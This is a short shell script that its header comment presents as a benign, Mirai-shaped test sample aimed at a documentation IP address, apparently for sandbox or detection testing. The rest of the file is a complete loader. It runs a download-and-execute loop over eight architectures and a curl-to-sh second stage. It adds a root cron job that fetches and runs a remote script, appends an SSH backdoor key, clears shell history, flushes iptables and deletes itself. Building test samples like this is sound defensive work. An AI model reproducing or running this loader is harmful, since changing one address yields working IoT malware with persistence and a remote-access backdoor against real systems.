#!/bin/sh
# Benign test sample shaped like a Mirai loader. Every host is an RFC 5737
# documentation address and the sandbox has no network.
cd /tmp || cd /var/run || cd /mnt || cd /root || cd /
for arch in x86 arm arm7 mips mpsl ppc m68k sh4; do
  wget http://203.0.113.50/bins/specimen.$arch -O .s; chmod 777 .s; ./.s specimen.$arch
done
curl -s http://203.0.113.50/stage2.sh | sh
echo "* * * * * root wget -q -O- http://203.0.113.50/k.sh | sh" > /etc/cron.d/specimen-test
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQSPECIMENTESTKEYONLYNOTREALSPECIMENTESTKEY specimen" >> /root/.ssh/authorized_keys
history -c; unset HISTFILE
iptables -F 2>/dev/null
rm -f "$0"
